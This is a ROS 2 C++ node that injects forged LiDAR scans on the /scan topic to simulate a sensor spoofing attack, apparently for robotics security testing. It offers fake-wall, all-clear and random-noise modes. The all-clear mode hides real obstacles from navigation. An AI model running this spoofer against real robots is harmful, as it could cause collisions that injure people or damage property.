// =============================================================================
// spoof_scan_node.cpp — Publishes fake LiDAR data to /scan to simulate
//                        sensor spoofing attack
// =============================================================================

#include <rclcpp/rclcpp.hpp>
#include <sensor_msgs/msg/laser_scan.hpp>
#include <chrono>
#include <random>
#include <cmath>

using namespace std::chrono_literals;

class SpoofScanNode : public rclcpp::Node
{
public:
    SpoofScanNode() : Node("spoof_scan_node"), gen_(std::random_device{}())
    {
        declare_parameter("mode", std::string("wall"));
        // "wall"     = inject a fake wall at close range
        // "clear"    = pretend all obstacles are gone (dangerous!)
        // "noise"    = random garbage values
        declare_parameter("duration_sec", 10.0);
        declare_parameter("wall_distance", 0.3);  // meters — fake wall distance
        declare_parameter("publish_rate", 10.0);   // Hz

        mode_          = get_parameter("mode").as_string();
        duration_      = get_parameter("duration_sec").as_double();
        wall_distance_ = get_parameter("wall_distance").as_double();
        double rate    = get_parameter("publish_rate").as_double();

        rclcpp::QoS qos(10);
        qos.best_effort();

        pub_ = create_publisher<sensor_msgs::msg::LaserScan>("/scan", qos);

        auto period = std::chrono::duration<double>(1.0 / rate);
        timer_ = create_wall_timer(
            std::chrono::duration_cast<std::chrono::nanoseconds>(period),
            std::bind(&SpoofScanNode::spoof, this));

        start_time_ = std::chrono::steady_clock::now();

        RCLCPP_WARN(get_logger(),
            "=== SENSOR SPOOF ATTACK STARTED === Mode: %s, Duration: %.1f sec",
            mode_.c_str(), duration_);
    }

private:
    void spoof()
    {
        auto elapsed = std::chrono::duration<double>(
            std::chrono::steady_clock::now() - start_time_).count();

        if (elapsed > duration_) {
            RCLCPP_WARN(get_logger(),
                "=== SENSOR SPOOF COMPLETE === Sent %zu fake scans", count_);
            timer_->cancel();
            rclcpp::shutdown();
            return;
        }

        auto msg = sensor_msgs::msg::LaserScan();
        msg.header.stamp = now();
        msg.header.frame_id = "lidar_link";
        msg.angle_min = 0.0;
        msg.angle_max = 2.0 * M_PI;
        msg.angle_increment = (2.0 * M_PI) / 640.0;
        msg.range_min = 0.05f;
        msg.range_max = 12.0f;
        msg.ranges.resize(640);

        if (mode_ == "wall") {
            // Inject a fake wall — all ranges at close distance
            std::fill(msg.ranges.begin(), msg.ranges.end(),
                      static_cast<float>(wall_distance_));
        } else if (mode_ == "clear") {
            // Pretend nothing is there — max range everywhere
            std::fill(msg.ranges.begin(), msg.ranges.end(), msg.range_max);
        } else {  // "noise"
            std::uniform_real_distribution<float> dist(0.1f, 12.0f);
            for (auto& r : msg.ranges) {
                r = dist(gen_);
            }
        }

        pub_->publish(msg);
        count_++;
    }

    rclcpp::Publisher<sensor_msgs::msg::LaserScan>::SharedPtr pub_;
    rclcpp::TimerBase::SharedPtr timer_;
    std::chrono::steady_clock::time_point start_time_;
    std::string mode_;
    double duration_;
    double wall_distance_;
    size_t count_ = 0;
    std::mt19937 gen_;
};

int main(int argc, char* argv[])
{
    rclcpp::init(argc, argv);
    rclcpp::spin(std::make_shared<SpoofScanNode>());
    rclcpp::shutdown();
    return 0;
}
